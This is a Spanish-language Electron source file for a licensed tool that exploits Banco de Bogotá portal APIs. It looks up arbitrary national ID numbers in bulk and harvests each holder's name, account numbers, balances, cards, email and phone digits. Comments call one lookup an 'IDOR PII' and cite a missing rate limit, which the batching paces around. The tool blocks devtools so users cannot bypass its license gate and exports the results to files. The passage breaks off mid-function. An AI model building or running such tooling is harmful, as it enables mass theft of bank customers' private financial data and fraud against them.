        cedula, nombre: na.nombre || null, tipoId: na.tipoId || null,
        cuenta: na.cuenta || null, tipoCuenta: na.tipoCuenta || null,
        banco: null, bancoId: null, estado: null, statusDirectory: null, preferredIndicator: null,
        consent: na.consent || null, effDt: null, effDtConsent: null,
        personType: null, llaves: [], keysDetalle: [],
        email: na.email || null, tel4: null, isCustomer: null, hasProducts: null,
        tieneTarjeta: na.tieneTarjeta, tarjetas: na.tarjetas || [],
        saldo: null, saldos: [], saldoResp: null, fuente: 'graphql-noauth',
        cuentasDetalle: na.cuentasDetalle || [], parcial: true,
        saldoNota: null,
      };
      // Saldeo por NUMERO DE CUENTA (GraphQL), nunca por llave.
      const gqCand = [];
      const gqPush = (num, tipo) => { if (!num) return; const id = normAcct(num), ty = String(tipo || '').toUpperCase(); if (!ty) return; if (!gqCand.some(c => c.acctId === id && c.acctType === ty)) gqCand.push({ acctId: id, acctType: ty }); };
      for (const c of (na.cuentasDetalle || [])) gqPush(c.numero, c.tipo);
      const gqSal = [];
      for (const c of gqCand) {
        const rb = await run(`window.__BB.raw('products-detail/balances/batch-inquiry', { productsInfo: [{ acctId: ${JSON.stringify(c.acctId)}, acctType: ${JSON.stringify(c.acctType)} }] })`).catch(() => null);
        const jj = rb && rb.dec; const ll = jj && jj.productBalanceInfoList;
        if (rb && rb.status === 200 && Array.isArray(ll) && ll.length && ll[0].balanceDetail) {
          gqSal.push({ cuenta: c.acctId, tipo: c.acctType, saldo: ll[0].balanceDetail, status: ll[0].status || null });
          if (!gqlOut.saldo) { gqlOut.saldo = ll[0].balanceDetail; gqlOut.saldoTipo = c.acctType; gqlOut.saldoCuenta = c.acctId; }
        }
      }
      gqlOut.saldos = gqSal;
      gqlOut._ksErr = err; // guardamos el motivo original (informativo)
      return gqlOut;
    }
    return { cedula, status: ksRaw && ksRaw.status, error: err };
  }
  const acc = keys.account, person = keys.personInfo || {};
  const out = { cedula, nombre: person.fullName || null, tipoId: person.custIdentType || null,
    cuenta: (na && na.cuenta) || null,
    tipoCuenta: (na && na.tipoCuenta) || null,
    banco: acc.bankName || null, bancoId: acc.bankId || null,
    estado: (acc.bankAcctStatus && acc.bankAcctStatus.statusDesc) || null,
    statusDirectory: acc.statusDirectory || null,
    preferredIndicator: acc.preferredIndicator || null,
    consent: acc.bankAcctStatus ? acc.bankAcctStatus.consent : null,
    effDt: (acc.bankAcctStatus && acc.bankAcctStatus.effDt) || null,
    effDtConsent: (acc.bankAcctStatus && acc.bankAcctStatus.effDtConsent) || null,
    personType: person.personType || null,
    llaves: (acc.keys || []).map(k => k.keyId).filter(Boolean),
    // keys detalladas (tipo + id) para el panel de detalle
    keysDetalle: (acc.keys || []).map(k => ({ tipo: k.keyType || null, id: k.keyId || null })),
    email: null, tel4: null, isCustomer: null, hasProducts: null, tieneTarjeta: null, tarjetas: [],
    saldo: null, saldos: [], saldoResp: null, fuente: 'sesion' };
  // Productos/cuentas leidos por GraphQL (para saldear por NUMERO de cuenta, no por llave).
  if (na && na.cuentasDetalle && na.cuentasDetalle.length) out.cuentasDetalle = na.cuentasDetalle;
  // Relleno con lo que ya trajo el GraphQL sin auth (si la sesión no lo dio).
  if (na) {
    if (!out.nombre && na.nombre) out.nombre = na.nombre;
    // na.cuenta viene de GraphQL (getActiveAccount). Solo se usa para mostrar;
    // el saldo se consulta por out.cuentasDetalle (GraphQL), nunca por llave.
    if (na.cuenta) { out.cuenta = na.cuenta; out.tipoCuenta = out.tipoCuenta || na.tipoCuenta; }
    out.email = out.email || na.email || null;
    out.celular = na.celular || null;
    out.telefono = na.telefono || null;
    out.direccion = na.direccion || null;
    out.ciudad = na.ciudad || null;
    if (na.tarjetas && na.tarjetas.length) { out.tarjetas = na.tarjetas; out.tieneTarjeta = true; }
  }
  // IDOR PII: register-basic-data por cedula -> nombre, email completo, ultimos 4 del telefono
  try {
    const rgb = await run(`window.__BB.raw('register-unchecked/get-register-basic-data', { customer: { identificationType: ${JSON.stringify(person.custIdentType || 'CC')}, identificationNumber: ${JSON.stringify(String(cedula))} } })`);
    const rg = rgb && rgb.dec;
    if (rgb && rgb.status === 200 && rg) {
      out.email = rg.email || null;
      out.tel4 = rg.phone || null;
      out.isCustomer = rg.isCustomer != null ? rg.isCustomer : null;
      out.hasProducts = rg.hasProducts != null ? rg.hasProducts : null;
      if (!out.nombre && rg.name) out.nombre = rg.name;
    }
  } catch (e) {}
  if (out.cuentasDetalle && out.cuentasDetalle.length) {
    // Saldear por NÚMERO DE CUENTA obtenido de GraphQL (todos los productos),
    // SOLO cuentas de GraphQL. NUNCA por llave ni keys-search.
    const cand = [];
    const pushC = (num, tipo) => {
      if (!num) return;
      const id = normAcct(num), ty = String(tipo || '').toUpperCase();
      if (!ty) return;
      if (!cand.some(c => c.acctId === id && c.acctType === ty)) cand.push({ acctId: id, acctType: ty });
    };
    for (const c of (out.cuentasDetalle || [])) pushC(c.numero, c.tipo);
    const saldos = [];
    for (const c of (cand.length ? cand : [])) {
      const rb = await run(`window.__BB.raw('products-detail/balances/batch-inquiry', { productsInfo: [{ acctId: ${JSON.stringify(c.acctId)}, acctType: ${JSON.stringify(c.acctType)} }] })`);
      const j = rb && rb.dec;
      const list = j && j.productBalanceInfoList;
      if (rb && rb.status === 200 && Array.isArray(list) && list.length && list[0].balanceDetail) {
        const it = list[0];
        saldos.push({ cuenta: c.acctId, tipo: c.acctType, saldo: it.balanceDetail, status: it.status || null });
        if (!out.saldo) { out.saldo = it.balanceDetail; out.saldoTipo = c.acctType; out.saldoCuenta = c.acctId; }
        out.saldoResp = out.saldoResp || j;
      } else if (rb && rb.status === 200) {
        out.saldoResp = out.saldoResp || j;
      }
    }
    out.saldos = saldos;
  }
  // Tarjetas de la cuenta consultada (products/v2/cards).
  // OJO: acctId vacio consulta las tarjetas del usuario de la sesion, no las del titular consultado.
  try {
    const cardAcct = out.cuenta ? normAcct(out.cuenta) : '';
    const rc = await run(`window.__BB.raw('products/v2/cards', { acctId: ${JSON.stringify(cardAcct)}, acctType: ${JSON.stringify(out.tipoCuenta || '')}, requireAllCards: '2', cardStatus: ['ALL'] })`);
    const jc = rc && rc.dec;
    if (rc && rc.status === 200 && jc && Array.isArray(jc.accountList)) {
      out.tarjetas = jc.accountList.map(c => ({
        numero: c.productNumber || null, tipo: c.productBankType || null,
        marca: c.franchise || null, estado: c.status || null,
      }));
      out.tieneTarjeta = out.tarjetas.length > 0;
    } else if (rc && rc.status === 409) {
      // El endpoint esta atado a la sesion: un 409 no significa que el titular no tenga tarjetas.
      out.tieneTarjeta = null;
      out.tarjetaError = (jc && (jc.backendErrorMessage || jc.errorMessage)) || 'No disponible con esta sesion';
    }
  } catch (e) {}
  return out;
}

// Version liviana para lotes grandes: solo resuelve documento -> cuenta/llaves.
// Evita register-basic-data y tarjetas (PII y endpoints session-scoped) y deja
// el saldo para una segunda fase con batch-inquiry de 20 cuentas por peticion.
async function consultarDocLite(cedula) {
  // FASE 0: GraphQL sin auth (no requiere sesión).
  const na = await consultarSinAuth(cedula);
  if (!ready) { await waitSpa(); }
  if (!ready) {
    if (na) {
      return { cedula, nombre: na.nombre || null, tipoId: na.tipoId || null, personType: null,
        cuenta: na.cuenta || null, tipoCuenta: na.tipoCuenta || null, banco: null, bancoId: null,
        cuentasDetalle: na.cuentasDetalle || [],
        estado: null, statusDirectory: null, preferredIndicator: null, consent: na.consent || null,
        effDt: null, effDtConsent: null, llaves: [], keysDetalle: [],
        tarjetas: na.tarjetas || [], tieneTarjeta: na.tieneTarjeta,
        email: na.email || null, celular: na.celular || null, telefono: na.telefono || null, telefono: na.telefono || null,
        saldo: null, saldos: [], saldoStatus: null, saldoNota: 'Sin sesión: saldo no disponible',
        fuente: 'graphql-noauth', error: null, status: 200, parcial: true };
    }
    return { cedula, error: 'app no lista: ' + (lastError || 'SPA no cargada') };
  }
  try {
    const vivo = await run(`(window.__BB.getTokenVivo && window.__BB.getTokenVivo())`).catch(() => null);
    if (vivo) await run(`window.__BB.setToken(${JSON.stringify(vivo)})`).catch(()=>{});
  } catch(e) {}
  const ksRaw = await run(`window.__BB.raw('transfer-account/immediate-payment/customer%2dkeys%2dsearch', { key: ${JSON.stringify(String(cedula))} })`);
  const keys = ksRaw && ksRaw.dec;
  if (!ksRaw || ksRaw.status !== 200 || !keys || !keys.account) {
    let err;
    if (ksRaw && ksRaw.net) err = 'Bloqueo temporal del servidor (reintenta en unos minutos)';
    else if (ksRaw && ksRaw.err === 'NO_TOKEN') err = 'Sin sesion. Inicia sesion en el portal.';
    else if (ksRaw && ksRaw.status === 401) err = 'Sesion expirada. Vuelve a iniciar sesion en el portal (la sesion dura ~1 hora).';
    else err = normErrMsg((keys && (keys.backendErrorMessage || (keys.customerErrorMessage && keys.customerErrorMessage.message))) || (ksRaw && ksRaw.err) || ('status ' + (ksRaw && ksRaw.status)));
    if (na && (na.cuenta || (na.cuentasDetalle && na.cuentasDetalle.length))) {
      return { cedula, nombre: na.nombre || null, tipoId: na.tipoId || null, personType: null,
        cuenta: na.cuenta || null, tipoCuenta: na.tipoCuenta || null,
        cuentasDetalle: na.cuentasDetalle || [],
        banco: null, bancoId: null, estado: null, statusDirectory: null, preferredIndicator: null,
        consent: na.consent || null, effDt: null, effDtConsent: null,
        llaves: [], keysDetalle: [],
        saldo: null, saldos: [], saldoStatus: null, saldoNota: null,
        fuente: 'graphql-noauth', parcial: true,
        tarjetas: na.tarjetas || [], tieneTarjeta: na.tieneTarjeta,
        email: na.email || null, celular: na.celular || null, telefono: na.telefono || null,
        error: null, status: 200, _ksErr: err };
    }
    return { cedula, status: ksRaw && ksRaw.status, error: err };
  }
  const acc = keys.account, person = keys.personInfo || {};
  return {
    cedula,
    nombre: person.fullName || null,
    tipoId: person.custIdentType || null,
    personType: person.personType || null,
    cuenta: (na && na.cuenta) || null,
    tipoCuenta: (na && na.tipoCuenta) || null,
    cuentasDetalle: (na && na.cuentasDetalle) || [],
    banco: acc.bankName || null,
    bancoId: acc.bankId || null,
    estado: (acc.bankAcctStatus && acc.bankAcctStatus.statusDesc) || null,
    statusDirectory: acc.statusDirectory || null,
    preferredIndicator: acc.preferredIndicator || null,
    consent: acc.bankAcctStatus ? acc.bankAcctStatus.consent : null,
    effDt: (acc.bankAcctStatus && acc.bankAcctStatus.effDt) || null,
    effDtConsent: (acc.bankAcctStatus && acc.bankAcctStatus.effDtConsent) || null,
    llaves: (acc.keys || []).map(k => k.keyId).filter(Boolean),
    keysDetalle: (acc.keys || []).map(k => ({ tipo: k.keyType || null, id: k.keyId || null })),
    saldo: null, saldos: [], saldoStatus: null, saldoNota: null,
    fuente: 'sesion',
    tarjetas: (na && na.tarjetas) || [], tieneTarjeta: na ? na.tieneTarjeta : null,
    email: (na && na.email) || null, celular: (na && na.celular) || null, telefono: (na && na.telefono) || null,
    error: null, status: 200
  };
}

async function consultarLoteGrande(arr, opts, sel) {
  const unique = [...new Set(arr)];
  const counts = new Map();
  for (const d of arr) counts.set(d, (counts.get(d) || 0) + 1);
  const requestedDelay = (opts && typeof opts.delay === 'number') ? opts.delay : 0;
  const requestedConc = (opts && typeof opts.concurrency === 'number' && opts.concurrency > 0) ? opts.concurrency : 4;
  // En lote grande bajamos la concurrencia y ponemos una pausa minima: 470
  // keys-search seguidos no deben convertirse en una rafaga.
  const delay = Math.max(requestedDelay, 450);
  const conc = Math.max(1, Math.min(requestedConc, 2));
  const t0 = Date.now();
  const byDoc = new Map();
  let next = 0, done = 0, stop = false;

  const sendPhase = (text) => { try { if (sel && !sel.isDestroyed()) sel.send('lote-phase', { text }); } catch(e) {} };

  async function worker() {
    while (!stop) {
      const i = next++;
      if (i >= unique.length) return;
      const doc = unique[i];
      let res;
      try { res = await consultarDocLite(doc); }
      catch (err) { res = { cedula: doc, error: String((err && err.message) || err) }; }
      byDoc.set(doc, res);
      done++;
      if (res && res.status === 401) { stop = true; return; }
      try { if (sel && !sel.isDestroyed()) sel.send('lote-progress', { index: done, total: unique.length, result: res, elapsed: Date.now() - t0 }); } catch(e) {}
      if (delay > 0) await new Promise(r => setTimeout(r, delay));
    }
  }

  try {
    const workers = [];
    for (let w = 0; w < Math.min(conc, unique.length); w++) workers.push(worker());
    await Promise.all(workers);
    if (stop) { clearBatchMark(); return { ok: false, code: 'SESION', error: 'Sesion expirada durante la fase de documentos. Vuelve a iniciar sesion.' }; }

    // Fase 2: saldos BBOG en lotes de 20 (solucion H-04).
    // Se saldea por NÚMERO DE CUENTA obtenido por GraphQL (getActiveAccount/
    // getInactiveAccount -> todos los productos del documento). NUNCA por llave..
    const byKey = new Map();
    for (const doc of unique) {
      const r = byDoc.get(doc);
      if (!r) continue;
      // Candidatos: solo cuentas de GraphQL (numero+tipo).
      const cand = [];
      const seen = new Set();
      const pushC = (num, tipo, origen) => {
        if (!num) return;
        const id = normAcct(num), ty = String(tipo || '').toUpperCase();
        if (!ty) return;
        const k = id + '|' + ty;
        if (seen.has(k)) return;
        seen.add(k);
        cand.push({ acctId: id, acctType: ty, origen: origen || 'graphql' });
      };
      for (const c of (r.cuentasDetalle || [])) pushC(c.numero, c.tipo, 'graphql');
      if (!cand.length) {
        r.saldoNota = r.bancoId && String(r.bancoId).padStart(4, '0') !== '0001'
          ? 'Entidad externa (' + (r.banco || r.bancoId) + '): saldo no consultable en core BBOG'
          : 'Sin cuenta/producto para consultar saldo';
        continue;
      }
      for (const c of cand) {
        const k = c.acctId + '|' + c.acctType;
        if (!byKey.has(k)) byKey.set(k, { acctId: c.acctId, acctType: c.acctType, origen: c.origen, docs: [] });
        byKey.get(k).docs.push(doc);
      }
      r.saldos = [];
      r.saldoFuente = 'graphql';
    }
    const items = [...byKey.values()];
    const chunks = Math.ceil(items.length / 20);
    sendPhase('saldos: 0/' + items.length + ' cuentas (' + chunks + ' peticiones de 20)');
    for (let i = 0; i < items.length; i += 20) {
      const chunk = items.slice(i, i + 20);
      const body = { productsInfo: chunk.map(x => ({ acctId: x.acctId, acctType: x.acctType })) };
      const rb = await run(`window.__BB.raw('products-detail/balances/batch-inquiry', ${JSON.stringify(body)})`).catch(err => ({ status: 0, err: String(err && err.message || err) }));
      const j = rb && rb.dec;
      const list = j && Array.isArray(j.productBalanceInfoList) ? j.productBalanceInfoList : null;
      if (rb && rb.status === 200 && list) {
        const map = new Map();
        for (const it of list) map.set(normAcct(it.accountId) + '|' + String(it.accountType || '').toUpperCase(), it);
        for (const x of chunk) {
          const it = map.get(x.acctId + '|' + x.acctType);
          for (const doc of x.docs) {
            const row = byDoc.get(doc);
            if (!row.saldos) row.saldos = [];
            if (it && it.balanceDetail) {
              row.saldos.push({ cuenta: x.acctId, tipo: x.acctType, saldo: it.balanceDetail, status: it.status || null, origen: x.origen });
              if (!row.saldo) { row.saldo = it.balanceDetail; row.saldoTipo = x.acctType; row.saldoCuenta = x.acctId; row.saldoStatus = it.status || null; row.saldoNota = null; }
            }
          }
        }
      } else {
        const e = (rb && (rb.status || rb.err)) || 'sin respuesta';
        for (const x of chunk) for (const doc of x.docs) {
          const row = byDoc.get(doc);
          if (!row.saldo) row.saldoNota = 'Error consultando saldo: ' + e;
        }
      }
      const processed = Math.min(i + chunk.length, items.length);
      sendPhase('saldos: ' + processed + '/' + items.length + ' cuentas (' + Math.floor(processed / 20) + '/' + chunks + ' peticiones)');
      if (delay > 0) await new Promise(r => setTimeout(r, delay));
    }
    // Normalizar: si una cuenta no devolvió saldo, dejar la nota.
    for (const doc of unique) {
      const r = byDoc.get(doc);
      if (!r || r.error) continue;
      if (Array.isArray(r.saldos) && r.saldos.length && !r.saldo) {
        r.saldo = r.saldos[0].saldo; r.saldoTipo = r.saldos[0].tipo; r.saldoCuenta = r.saldos[0].cuenta; r.saldoNota = null;
      }
      if (!r.saldo && !r.saldoNota) r.saldoNota = 'Sin registro de saldo para esta cuenta/tipo';
    }

    const rows = arr.map((doc, i) => {
      const base = byDoc.get(doc) || { cedula: doc, error: 'No procesado' };
      const n = counts.get(doc) || 1;
      return Object.assign({}, base, { _idx: i + 1, ocurrencias: n, duplicado: n > 1 });
    });
    clearBatchMark();
    const coolAfter = startCooldown();
    return { ok: true, results: rows, cooldown: coolAfter };
  } catch (err) {
    clearBatchMark();
    return { ok: false, code: 'ERROR', error: String((err && err.message) || err) };
  }
}

function createBankWindow() {
  if (!uiWin || bankWin) return bankWin;
  // Modal compacta hija de la app: mismo programa, sin boton propio en la barra de tareas.
  const W = 480, H = 700;
  const pb = uiWin.getBounds();
  const wa = screen.getDisplayMatching(pb).workArea;
  const x = Math.max(wa.x, Math.min(Math.round(pb.x + (pb.width - W) / 2), wa.x + wa.width - W));
  const y = Math.max(wa.y, Math.min(Math.round(pb.y + (pb.height - H) / 2), wa.y + wa.height - H));
  bankWin = new BrowserWindow({
    parent: uiWin,
    modal: false,
    show: true,
    width: W, height: H, x, y,
    resizable: false, minimizable: false, maximizable: false, fullscreenable: false,
    skipTaskbar: true, autoHideMenuBar: true,
    title: 'Iniciar sesión · Banco de Bogotá',
    icon: path.join(__dirname, '..', 'assets', 'icon.ico'),
    webPreferences: { partition: 'persist:bbog', contextIsolation: false, nodeIntegration: false }
  });
  bankWin.loadURL(PORTAL);
  // Si la carga falla (red/WAF/certificado), avisar a la UI en vez de quedar en blanco.
  bankWin.webContents.on('did-fail-load', (ev, code, desc, url, isMain) => {
    if (!isMain) return;
    try { if (uiWin && !uiWin.isDestroyed()) uiWin.webContents.send('bank-load-failed', { code, desc, url }); } catch (_) {}
  });
  bankWin.webContents.on('did-stop-loading', async () => { try { await waitSpa(45000); } catch (e) {} });
  // Cuando termine de cargar cualquier página, reintentar inyectar/detectar
  bankWin.webContents.on('did-navigate', async () => { ready = false; try { await new Promise(r=>setTimeout(r,2000)); await waitSpa(30000); } catch(e){} });
  // Cerrar con la X solo oculta la modal; la app sigue viva con el portal en segundo plano.
  bankWin.on('close', (e) => {
    if (!quitting) { e.preventDefault(); bankWin.hide(); if (uiWin) uiWin.focus(); }
  });
  bankWin.on('closed', () => { bankWin = null; ready = false; });
  return bankWin;
}

function createOracleWindow() {
  if (oracleWin) { try { oracleWin.show(); oracleWin.focus(); } catch (e) {} return oracleWin; }
  oracleWin = new BrowserWindow({
    width: 1180, height: 860, minWidth: 900, minHeight: 640,
    title: 'Oráculo BBOG — register-basic-data',
    icon: path.join(__dirname, '..', 'assets', 'icon.ico'),
    parent: uiWin || undefined,
    webPreferences: { preload: path.join(__dirname, 'oraculo-preload.js'), contextIsolation: true, nodeIntegration: false }
  });
  try { oracleWin.webContents.on('will-navigate', (ev, url) => { if (!/^file:\/\//i.test(String(url))) ev.preventDefault(); }); oracleWin.webContents.setWindowOpenHandler(() => ({ action: 'deny' })); } catch (_) {}
  try { oracleWin.setMenuBarVisibility(false); oracleWin.webContents.on('before-input-event', (ev, input) => {
    if ((input.control && input.shift && (input.key === 'I' || input.key === 'i' || input.key === 'J' || input.key === 'j' || input.key === 'C' || input.key === 'c')) || input.key === 'F12') ev.preventDefault();
  }); oracleWin.webContents.on('devtools-opened', () => { try { oracleWin.webContents.closeDevTools(); } catch (_) {} }); } catch (_) {}
  oracleWin.loadFile(path.join(__dirname, 'oraculo.html'));
  oracleWin.on('closed', () => { oracleWin = null; });
  return oracleWin;
}

function createWindows() {
  uiWin = new BrowserWindow({
    width: 1180, height: 820, title: 'Consulta BBOG', icon: path.join(__dirname, '..', 'assets', 'icon.ico'),
    webPreferences: { preload: path.join(__dirname, 'preload.js'), contextIsolation: true, nodeIntegration: false, sandbox: true }
  });
  // Sin devtools ni menu: el usuario no puede abrir consola para saltarse el gate.
  try { uiWin.setMenuBarVisibility(false); uiWin.webContents.on('before-input-event', (e, input) => {
    if ((input.control && input.shift && (input.key === 'I' || input.key === 'i' || input.key === 'J' || input.key === 'j' || input.key === 'C' || input.key === 'c')) || input.key === 'F12') e.preventDefault();
  }); uiWin.webContents.on('devtools-opened', () => { try { uiWin.webContents.closeDevTools(); } catch (_) {} }); } catch (_) {}
  try { uiWin.webContents.on('will-navigate', (ev, url) => { if (!/^file:\/\/.*src\/index\.html/i.test(String(url))) ev.preventDefault(); }); uiWin.webContents.setWindowOpenHandler(() => ({ action: 'deny' })); } catch (_) {}
  uiWin.loadFile(path.join(__dirname, 'index.html'));
  // Al cerrar la interfaz, terminar tambien el portal oculto (evita proceso fantasma).
  uiWin.on('closed', () => {
    uiWin = null; quitting = true;
    try { if (bankWin) bankWin.destroy(); } catch (e) {}
    bankWin = null; ready = false;
    app.quit();
  });
  // NO abrir el portal al arrancar: la consulta rapida (GraphQL sin sesion) no lo
  // necesita. El portal se crea solo cuando el usuario pulsa "Iniciar sesion"
  // o cuando se activa "Incluir saldo".
}

// Abre (o reutiliza) el portal de login a peticion explicita del usuario.
ipcMain.handle('bank-login-result', async () => {
  const r = await run(`window.__BBONLOGIN_DONE || null`).catch(() => null);
  if (r && r.tok) {
    saveToken(r.tok, r.st && r.st.fullName ? (r.st.fullName + (r.st.identificationNumber ? ' ('+r.st.identificationNumber+')' : '')) : null);
    await run(`window.__BBONLOGIN_DONE = null`).catch(()=>{});
    if (bankWin) { try { bankWin.hide(); } catch(e){} if (uiWin) uiWin.focus(); }
    return { ok:true, token: r.tok, user: r.st };
  }
  return { ok:false };
});

ipcMain.handle('open-bank', async () => {
  try {
    createBankWindow();
    if (!bankWin) return { ok: false, error: 'no se pudo crear la ventana del portal' };
    if (!bankWin.isVisible()) bankWin.show();
    bankWin.setAlwaysOnTop(true);
    bankWin.focus();
    bankWin.moveTop();
    // Quitar always-on-top despues de 1.5s para no quedar sobre todo.
    setTimeout(() => { try { if (bankWin && !bankWin.isDestroyed()) bankWin.setAlwaysOnTop(false); } catch (_) {} }, 1500);
    // El formulario del banco no monta (CDN caido): pintamos el login propio.
    const formR = await showLoginForm().catch(e => ({ ok:false, why:String(e && e.message) }));
    return { ok: true, visible: bankWin.isVisible(), form: formR };
  } catch (err) {
    console.error('[open-bank] error:', err && err.message);
    return { ok: false, error: String((err && err.message) || err) };
  }
});

ipcMain.handle('open-oracle', () => { const gOO = licGate(); if (gOO) return { ok: false, code: gOO.code, error: gOO.error }; createOracleWindow(); return true; });
ipcMain.handle('oracle-query', async (e, docs, opts) => {
  const gOQ = licGate(); if (gOQ) return { ok: false, code: gOQ.code, error: gOQ.error, resultados: [] };
  const win = BrowserWindow.fromWebContents(e.sender);
  return await oracle.queryMany(docs, opts, (p) => {
    try { if (win && !win.isDestroyed()) win.webContents.send('oracle-progress', p); } catch (_) {}
  });
});
ipcMain.handle('oracle-save', async (e, payload) => {
  const gOS = licGate(); if (gOS) return gOS;
  try {
    const p = payload || {};
    const defaultName = String(p.defaultName || 'oraculo_bbog.json');
    const filters = Array.isArray(p.filters) && p.filters.length ? p.filters : [{ name: 'Todos', extensions: ['*'] }];
    const res = await dialog.showSaveDialog(oracleWin || uiWin || undefined, {
      title: 'Guardar exportación del oráculo',
      defaultPath: path.join(app.getPath('documents'), defaultName),
      filters,
    });
    if (!res || res.canceled || !res.filePath) return { ok: false, canceled: true };
    fs.writeFileSync(res.filePath, String(p.content == null ? '' : p.content), 'utf8');
    return { ok: true, path: res.filePath, bytes: Buffer.byteLength(String(p.content == null ? '' : p.content), 'utf8') };
  } catch (err) {
    return { ok: false, error: String((err && err.message) || err) };
  }
});

ipcMain.handle('status', async () => {
  if (!bankWin) return { ready:false, error:'ventana del portal cerrada' };
  const info = await run(`({ url: location.href, rs: document.readyState, wp: typeof window['webpackChunkbbog_pb_frontend_transfers_app'] })`).catch(() => ({}));
  if (bankWin && bankWin.isVisible()) await unstickLogin();
  let hasTok = false, user = null;
  try {
    // Detectar login nuevo aunque el SPA no dispare navegacion (la UI llama status cada 8 s).
    const vivo = await run(`(window.__BB&&window.__BB.getTokenVivo)?window.__BB.getTokenVivo():null`).catch(() => null);
    if (vivo) {
      const cur = await run(`(window.__BB&&window.__BB.token)?window.__BB.token:null`).catch(() => null);
      if (vivo !== cur) await run(`window.__BB.setToken(${JSON.stringify(vivo)})`).catch(() => {});
      const saved = loadToken();
      if (!saved || saved.token !== vivo) {
        const st = await run(`(window.__BB&&window.__BB.getAuthState)?window.__BB.getAuthState():null`).catch(() => null);
        saveToken(vivo, st && st.fullName ? (st.fullName + (st.identificationNumber ? ' ('+st.identificationNumber+')' : '')) : null);
        if (bankWin && bankWin.isVisible()) { bankWin.hide(); if (uiWin) uiWin.focus(); }
      }
    }
    const t = await run(`(window.__BB&&window.__BB.getToken)?window.__BB.getToken():null`);
    hasTok = !!t;
    const st = await run(`(window.__BB&&window.__BB.getAuthState)?window.__BB.getAuthState():null`);
    if (st && st.fullName) user = st.fullName + (st.identificationNumber ? ' ('+st.identificationNumber+')' : '');
  } catch (e) {}
  return { ready, info, error: lastError, hasToken: hasTok, user };
});
ipcMain.handle('show-bank', async () => {
  if (!uiWin) return false;
  if (!bankWin) createBankWindow();
  if (bankWin) { bankWin.show(); bankWin.focus(); }
  return true;
});
ipcMain.handle('reload-bank', async () => {
  if (!uiWin) return false;
  if (!bankWin) createBankWindow();
  if (bankWin) { ready = false; lastError = null; bankWin.webContents.reload(); }
  return true;
});
ipcMain.handle('init', async () => { const ok = await waitSpa(); return { ok, error: lastError }; });
ipcMain.handle('set-token', async (e, t) => { manualToken = t || null; if (ready) await run(`window.__BB.setToken(${JSON.stringify(manualToken||'')})`).catch(()=>{}); return true; });
ipcMain.handle('raw-call', async (e, route, body) => {
  const gRaw = licGate(); if (gRaw) return { status: 403, code: gRaw.code, error: gRaw.error };
  return await run(`window.__BB.raw(${JSON.stringify(String(route))}, ${JSON.stringify(body||{})})`).catch(err => ({ status: 0, diagErr: String(err && err.message || err) })); });
ipcMain.handle('consulta-lote', async (e, cedulas, opts) => {
  // Gate de licencia: no consulta sin licencia activa (anti-bypass de UI)
  const gLote = licGate(); if (gLote) return gLote;
  const arr = (cedulas || []).map(s => String(s).trim()).filter(Boolean);
  if (!arr.length) return { ok: false, code: 'VACIO', error: 'No hay cédulas para consultar.' };
  if (arr.length > MAX_LOTE) return { ok: false, code: 'LIMITE', error: 'Máximo ' + MAX_LOTE + ' documentos por lote (recibidos ' + arr.length + '). Divide la lista.' };
  const cool = cooldownInfo();
  if (cool.active) return { ok: false, code: 'ENFRIAMIENTO', error: 'Enfriamiento activo.', remainingMs: cool.remainingMs };
  // Marca de lote en curso: si la app se cierra a mitad, el próximo arranque aplica enfriamiento.
  markBatchStart();

  // Lotes grandes: pipeline optimizado (keys-search + batch-inquiry de 20).
  // El tope de 100 era de la app, no del banco; el informe H-04 documenta 20
  // cuentas por peticion y ausencia de rate-limit en batch-inquiry.
  if (arr.length > 100) return await consultarLoteGrande(arr, opts, e.sender);

  const delay = (opts && typeof opts.delay === 'number') ? opts.delay : 0;
  const conc = (opts && typeof opts.concurrency === 'number' && opts.concurrency > 0) ? Math.min(opts.concurrency, 12) : 4;
  const sel = e && e.sender;
  const results = new Array(arr.length);
  const total = arr.length;
  const t0 = Date.now();
  let nextIdx = 0;
  let doneCount = 0;
  async function worker() {
    while (true) {
      const my = nextIdx++;
      if (my >= arr.length) return;
      const c = arr[my];
      let res;
      try { res = await consultarCedula(c); }
      catch (err) { res = { cedula: c, error: String((err && err.message) || err) }; }
      results[my] = res;
      doneCount++;
      if (sel && !sel.isDestroyed()) sel.send('lote-progress', { index: doneCount, total, result: res, elapsed: Date.now() - t0 });
      if (delay > 0) await new Promise(r => setTimeout(r, delay));
    }
  }
  const workers = [];
  for (let w = 0; w < Math.min(conc, arr.length); w++) workers.push(worker());
  await Promise.all(workers);
  // Al terminar el lote se activa el enfriamiento (persistente entre reinicios).
  clearBatchMark();
  const coolAfter = startCooldown();
  return { ok: true, results, cooldown: coolAfter };
});

// Estado del enfriamiento (la UI lo consulta al abrir y tras cada lote)
ipcMain.handle('cooldown-status', () => cooldownInfo());

// Exportación robusta desde el proceso principal (no depende de descargas blob del renderer).
// Funciona en cualquier momento, incluso con 1 solo registro o a mitad de un lote.
// Carpeta de exportacion segura: Documents -> si falla, Downloads -> si falla, userData.
function exportDir() {
  const cands = [];
  try { cands.push(app.getPath('documents')); } catch (_) {}
  try { cands.push(app.getPath('downloads')); } catch (_) {}
  try { cands.push(app.getPath('userData')); } catch (_) {}
  cands.push(process.env.USERPROFILE ? path.join(process.env.USERPROFILE, 'Documents') : null);
  cands.push(app.getPath('temp'));
  for (const d of cands) {
    if (!d) continue;
    try { fs.mkdirSync(d, { recursive: true }); fs.accessSync(d, fs.constants.W_OK); return d; } catch (_) {}
  }
  return app.getPath('temp');
}

// Guarda el contenido en una ruta escribible; si el destino directo falla,
// prueba un nombre alterno para no perder la exportacion.
function guardarSeguro(destino, contenido, defaultName) {
  const intentos = [destino];
  const base = path.basename(destino || defaultName || 'consulta_bbog.csv');
  const ext = path.extname(base);
  const stem = base.slice(0, base.length - ext.length);
  const ts = new Date().toISOString().replace(/[:.]/g, '-').slice(0, 19);
  intentos.push(path.join(exportDir(), stem + '_' + ts + ext));
  let ultimoErr = null;
  for (const ruta of intentos) {
    if (!ruta) continue;
    try {
      fs.mkdirSync(path.dirname(ruta), { recursive: true });
      fs.writeFileSync(ruta, contenido, 'utf8');
      return { ok: true, path: ruta, bytes: Buffer.byteLength(contenido, 'utf8') };
    } catch (err) { ultimoErr = err; }
  }
  return { ok: false, error: String((ultimoErr && ultimoErr.message) || ultimoErr || 'sin permisos') };
}

// Exportacion robusta desde el proceso principal.
// - Intenta mostrar el dialogo 'Guardar como'.
// - Si el dialogo no puede abrirse (portable en %TEMP%, sesion sin permisos,
//   dialogos bloqueados), guarda directo en Documents/Downloads/userData.
// - payload.direct = true  -> se salta el dialogo y guarda directo (respaldo de la UI).
ipcMain.handle('export-file', async (e, payload) => {
